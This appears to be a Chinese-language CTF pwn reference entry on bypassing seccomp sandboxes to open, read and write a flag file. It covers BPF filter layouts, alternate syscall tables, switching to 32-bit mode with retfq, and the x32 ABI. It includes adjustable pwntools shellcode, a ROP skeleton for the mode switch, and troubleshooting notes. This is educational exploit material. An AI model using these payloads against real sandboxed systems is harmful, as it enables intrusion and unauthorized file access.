---
id: seccomp-orw-and-arch-switch
title: "Seccomp ORW 绕过：备用 syscall、retfq 切 32 位与 BPF 判读"
category: 02-Pwn
subcategory: sandbox
summary: "识别 seccomp BPF 限制，用备用 syscall 或切换 ABI 完成 ORW。"
glibc_versions: ["any"]
arch: [amd64, i386]
platform: [linux]
primitives: [code-execution, syscall-control]
provides: [sandbox-bypass, file-read]
mitigations_bypass: [seccomp, aslr, nx]
reliability: medium
verified_on: []
tags: [seccomp, bpf, orw, openat, sendfile, readv, openat2, retfq, x32, x32-abi, audit-arch, int-0x80]
sources:
  - "D:/Workspace/ctf/ctf-skills/ctf-pwn/rop-advanced.md"
  - "D:/Workspace/ctf/ctf-skills/ctf-pwn/advanced.md"
  - "D:/Workspace/ctf/ctf-skills/ctf-pwn/scripts/seccomp_orw_generator.py"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/sandbox/seccomp/c-sandbox-escape.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

seccomp 过滤器一旦由 `prctl(PR_SET_NO_NEW_PRIVS,1)` + `prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, &prog)` 或 `seccomp(SECCOMP_SET_MODE_FILTER,...)` 安装，就没有用户态“关闭/改写”接口；无特权攻击者能做的是更换 syscall 号、参数位置、执行架构（ABI）或利用过滤器遗漏。先确认过滤器和允许面，再决定能否 ORW。

| 检查项 | 命令 / 依据 | 判读 |
|---|---|---|
| 是否启用 filter mode | `grep -E 'Seccomp|NoNewPrivs' /proc/self/status` | `Seccomp: 2` 为 BPF filter；0 为未启用 |
| BPF 反汇编 | `seccomp-tools dump ./vuln` | 查看 `A = arch`、`A = syscall`、参数比较、每条 `return` 动作 |
| 动态安装时机 | `strace -f -e prctl,seccomp ./vuln`，或断在安装调用之后 | 过滤可能在读取输入后、`fork` 后或 `execve` 前安装 |
| 架构检查 | BPF 起始附近是否有 `if (A != ARCH_X86_64) ...` | 缺少 arch 检查是 `int 0x80`/x32 兼容面存在的前提之一 |
| 内核 ABI 开关 | `CONFIG_X86_X32_ABI`、`CONFIG_MODULES` 等（`/proc/config.gz` 或内核配置） | x32 号可用性、`modprobe`/`execveat` 等需对应配置 |
| 允许的 syscall 面 | `return ALLOW` 对应的编号/范围 | 例如只允许 `open/read/write/exit` 时，换 `sendfile` 必须确认它的编号被允许或落在遗漏分支 |

`seccomp_data` 传给 BPF 的精确布局（x86-64/i386 内核相同；64 字节）：

| 偏移 | 字段 | 类型 | 说明 |
|---:|---|---|---|
| 0x00 | `nr` | `int` | syscall number；x32 号含 bit 30 标志 |
| 0x04 | `arch` | `__u32` | `AUDIT_ARCH_X86_64 = 0xC000003E`；`AUDIT_ARCH_I386 = 0x40000003` |
| 0x08 | `instruction_pointer` | `__u64` | 触发 syscall 的用户指令地址 |
| 0x10–0x38 | `args[0..5]` | 6×`__u64` | 依次为 arg0@0x10、arg1@0x18、…、arg5@0x38 |

常见 BPF 返回动作（`SECCOMP_RET_*` 高 16 位）：`KILL_PROCESS=0x80000000`、`KILL_THREAD=0x00000000`、`TRAP=0x00030000`、`ERRNO=0x00050000 | errno`、`TRACE=0x7ff00000`、`LOG=0x7ffc0000`、`ALLOW=0x7fff0000`。`ERRNO(0)` 表示“不执行 syscall 但返回成功 0”，可能被程序误当成合法 fd；`KILL_PROCESS` 则会杀掉整个线程组。

备用 syscall 表（编号以目标架构/内核头文件为准；表中为 Linux 常见 ABI）：

| 需求 | x86-64 编号与接口 | i386 编号与接口 | 生效前提 |
|---|---|---|---|
| 打开文件 | `open=2`、`openat=257`、`openat2=437` | `open=5`、`openat=295` | 对应编号未被 KILL；`openat` 用 `AT_FDCWD=-100`；`openat2` 需 Linux ≥5.6 |
| 读文件 | `read=0`、`readv=19` | `read=3`、`readv=145` | `readv` 传 `struct iovec *`，参数布局不同 |
| 写出内容 | `write=1`、`writev=20`、`sendfile=40` | `write=4`、`writev=146`、`sendfile=187` | `sendfile(out_fd, in_fd, NULL, count)` 可直接把文件 fd 发到 stdout/socket |
| 结束 | `exit=60`、`exit_group=231` | `exit=1`、`exit_group=252` | 不使用 `execve` 也能完成任务 |

`openat(dirfd, pathname, flags, mode)` 的 flags 常为 `O_RDONLY=0`；`openat2(dirfd, pathname, &open_how, sizeof)` 的 `struct open_how` 为 24 字节：`u64 flags; u64 mode; u64 resolve;`（Linux ≥5.6）。`readv` 的 iovec 为 `{void *iov_base; size_t iov_len;}`；只读一段文件时 `iovcnt=1`，但过滤器只看到 `readv` 的 syscall nr 和指针参数，不检查 iovec 指向的内容。`sendfile` 用 `offset=NULL` 从文件当前偏移读写；out_fd 必须是文件、pipe 或 socket 等支持的目标。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

**判读优先于盲试**。如果过滤器用 libseccomp 生成，通常已检查 `AUDIT_ARCH_X86_64` 并对非 x86-64 返回 KILL，此时 `retfq` 切到 i386 兼容模式执行 `int 0x80` 会直接触发错误架构分支；如果它只按 64 位 syscall 号精确比较或在 x86-64 分支里白名单，兼容模式才可能成为绕过面。`seccomp-tools dump` 要看清 arch 比较、默认动作、允许号范围、参数约束与 `return` 动作；BPF 中没有“只允许少数调用”这一抽象，只有逐分支结果。

**x32 不是 `retfq`**。`x32` ABI 仍在长模式下用 `syscall` 进入内核，但 syscall 号带 `__X32_SYSCALL_BIT=0x40000000`（例如 `execve=0x4000003B`），seccomp 的 `arch` 通常仍为 `AUDIT_ARCH_X86_64`；若过滤器只比较低编号 59 就会漏掉。这要求内核编译 `CONFIG_X86_X32_ABI`，且 x32 使用 32 位指针，参数地址必须在 <4GB 可访问范围；并不是所有发行版都启用该 ABI。先确认内核配置，并考虑过滤器是否显式检查/拒绝 x32 位。

**retfq 切 32 位兼容模式**：在 64 位 long mode 下，`retfq`（REX.W 的 far return）从栈上弹出 64 位 RIP 和 64 位 CS 槽（共 16 字节）。`CS=0x23` 进入 IA-32e 兼容模式，随后是 32 位代码段；普通 `retf`（32 位操作数）只弹 EIP 和 CS 各 4 字节（共 8 字节），两者栈消耗不同，必须 `objdump -d` 看 gadget 字节并确认。典型 64 位链的 far-return 帧：

```text
低地址 -> [RIP 目标：低 32 位兼容模式代码地址 (qword)] [CS=0x23 (qword)] -> 高地址
; 平台为 retf (32-bit operand) 时则是 [EIP dword][CS dword]
```

切换后若再用 32 位 `int 0x80` 调 i386 syscall，参数在 ebx/ecx/edx/esi/edi/ebp，syscall 号在 eax；32 位 `open=5, read=3, write=4, exit=1` 与 64 位编号不同。但这只在过滤器未对 `AUDIT_ARCH_I386` 做同样拦截时有效。常见陷阱：兼容模式下有效 `ESP` 只有低 32 位，若当前 64 位栈指针（如 `0x7fff...`）高于 4GB，切入 32 位后会截断而崩溃；必须先把栈切到 <4GB 的映射区，或使用已经位于低 4GB 的固定 RWX 页面存放 32 位 shellcode。`mmap(MAP_FIXED)`/`mprotect` 也可能被过滤器拦截，此时无法凭 retfq 生成新可执行低地址页面。

**如果需 64 位读/写而过滤器只挡 64 位 open**：可在兼容模式只调用 32 位 `open` 得到 fd，再切回 `CS=0x33` 的长模式执行 64 位 `read/write`。从 32 位模式返回长模式要用 far jump/far return（如 push 0x33 + 目标址 + retf）并需要低 4GB 可执行入口/跳板；64 位目标若在高地址不能直接由 32 位 far return 指向。fd 编号、栈指针和阶段间寄存器传递要自行保存；跨模式切换本身不会重置 seccomp 过滤器，过滤器继续对后续每次 syscall 生效。

**ORW 链约束**：没有 `execve` 时依赖文件已知路径；`openat` 返回 fd（常见 3，但可能被已占用 fd 影响），后续 `readv`/`sendfile` 必须使用实际返回值，不能硬编码 fd=3。`sendfile` 的 count 若为 0 或文件偏移为空指针，行为由接口规定；检查文件长度未知时给一个足够大的 count 或循环。若输出 stdout 被关闭/重定向，写出目标不是 fd 1；考虑 socket fd 或先 `dup2`（若允许）。过滤器可能限制 `write` 的第三个参数上限、buffer 地址或仅允许 fd=1，`sendfile` 的参数结构同样可能被按参数规则检查。shellcode 中若需 `mprotect` 而它不被允许，优先寻找已有的 RWX 段/可执行 BSS，或改用 ROP 中已存在的可写内存。

**方法选择顺序**：先看是否有已允许的等价调用（`openat`/`openat2`/`sendfile`/`readv`/`writev`/`sendto`），再判断过滤器 arch 检查是否缺失以决定 `int 0x80`/x32，最后才考虑切模式。不要一看到禁 `execve` 就直接写 `retfq`：如果目标是完整白名单且无低位 RWX 内存，`retfq` 只会多一个崩溃点。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

**x86-64 openat + readv + sendfile shellcode（不依赖 execve）**：

```python
from pwn import *
context.clear(arch="amd64", os="linux")
context.binary = elf = ELF("./vuln", checksec=False)
sc = asm(r'''
    lea rbx, [rip + path]
    mov eax, 257              /* openat */
    mov rdi, -100             /* AT_FDCWD */
    mov rsi, rbx
    xor edx, edx              /* O_RDONLY */
    xor r10d, r10d             /* mode = 0 */
    syscall
    mov r12d, eax             /* fd */
    sub rsp, 0x200
    lea rax, [rsp + 0x10]     /* iov_base = stack buffer */
    mov [rsp], rax
    mov qword ptr [rsp + 8], 0x100  /* iov_len */
    mov eax, 19               /* readv */
    mov rdi, r12
    mov rsi, rsp
    mov edx, 1
    syscall
    mov r10, rax              /* count = bytes read */
    mov eax, 40               /* sendfile(1, fd, NULL, count) */
    mov rdi, 1
    mov rsi, r12
    xor edx, edx
    syscall
    mov eax, 60               /* exit */
    xor edi, edi
    syscall
path: .asciz "/flag"
''')
# 送入方式取决于漏洞：写入 RWX/BSS 后跳转，或作为 ROP read 的第二阶段
```

若目标禁止 `readv` 但允许 `read`，把上述 `mov eax,19; mov rsi,rsp; mov edx,1` 改为对 `[rsp+0x10]` 调用 `read`，其余保持；若禁止 `sendfile` 但允许 `writev`，用包含 `{buf,len}` 的 `iovec` 调用 `writev(1, iov, 1)`。

**retfq 模式切换 ROP 骨架（需低 4GB RWX 映射；`POP_RSP_RET`、`RETFQ`、`READ_PLT` 由目标确定）**：

```python
LOW = 0x10000000              # 低 4GB、mmap 为 RWX 的占位地址
CODE32 = LOW + 0x100          # 32 位 shellcode 的入口
# 1) 先通过 ROP/mmap 映射 LOW（MAP_FIXED|MAP_ANONYMOUS|MAP_PRIVATE, prot=7），
#    再通过 read(0, LOW, 0x1000) 写入下面的低地址 stage 和 32 位 shellcode。
low_stage = flat([
    RETFQ,                     # LOW+0x00: 切栈后会 ret 到这里
    CODE32,                    # LOW+0x08: retfq 弹出 RIP（兼容模式低 32 位入口）
    0x23,                      # LOW+0x10: retfq 弹出 CS -> 32 位兼容模式
])
# 2) 高地址 ROP：设好 rsp=LOW 后执行下面这段；pop rsp; ret 会从 LOW 取 retfq
rop_chain  = flat([POP_RSP_RET, LOW])
# 若没有 pop rsp，可用 leave;ret 或 xchg rsp,rax 等；必须确保最终 rsp < 4GB
# 32 位 shellcode 可以从 CODE32 开始，例如用 int 0x80 调 i386 open/read/write
```

**检查过滤器（离线/本机）**：

```bash
seccomp-tools dump ./vuln | sed -n '1,80p'
# 例：关注 0x20 0x00 0x00 0x00000004（加载 arch）和后续 JEQ/JSET/RET
# 若过滤器含 arch==AUDIT_ARCH_X86_64 且其它 arch 返回 KILL，则 int 0x80 方案先排除
grep -E 'Seccomp|NoNewPrivs' /proc/self/status
strace -f -e trace=prctl,seccomp,execve,openat,readv,sendfile ./vuln
```

**x32 编号探测**（仅当 `CONFIG_X86_X32_ABI` 与低地址参数满足时）：

```python
# 例：x32 execve 号为 0x40000000 | 59；不要把它当成兼容模式的 retfq
# 其地址参数仍须 < 4GB；如果过滤器显式检查 nr & 0x40000000 或 arch，则无效
x32_execve = 0x40000000 | 59
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 症状 | 根因 | 直接修法 |
|---|---|---|
| `int 0x80` 切过去后 `Bad system call`/SIGSYS | 过滤器检查 `AUDIT_ARCH_X86_64` 并对 i386 返回 KILL；或规则显式拒绝 i386 号 | 先看 `seccomp-tools dump` 的 arch 分支；无 arch 豁免时放弃 retfq 路线，改用 x32/等价 64 位 syscall 或泄漏过滤器未覆盖的调用 |
| retfq 执行后崩溃在低地址或栈上 | 用 `p32` 给 `retfq` 只准备了 8 字节；或切换后 ESP 从高地址被截断 | 按 gadget 实际编码准备 16 字节 far-return 帧 `[p64(RIP)][p64(0x23)]`；先用 `pop rsp`/迁移把栈移到 <4GB 映射，再执行 retfq |
| openat 返回 3，但 readv/sendfile 失败 | fd 不是 3；过滤器限制 readv/sendfile 参数；iovec/计数地址或 offset 指针错误 | 使用 `openat` 的实际返回值保存 fd；GDB/strace 检查参数和被拒 syscall；确保 `offset=NULL`、`count` 合法，必要时改 `read`/`writev` |
| 切换回 64 位后地址不可达 | 32 位 far return 只能给 32 位目标地址，而 libc/栈在高地址 | 把 64 位入口/跳板放在低 4GB RWX 区；`retf`/`ljmp` 目标需低位地址，别直接返回高地址 libc |
| 本地绕过成功，远程失败 | 远程过滤器多检查了 arch/参数/编号，内核禁用了 x32，或映射/权限不同 | 从远程二进制重新 dump 过滤器，确认内核配置和可用映射；检查 `prctl` 安装时机与默认动作；不要在未验证 arch 检查时依赖兼容模式 |
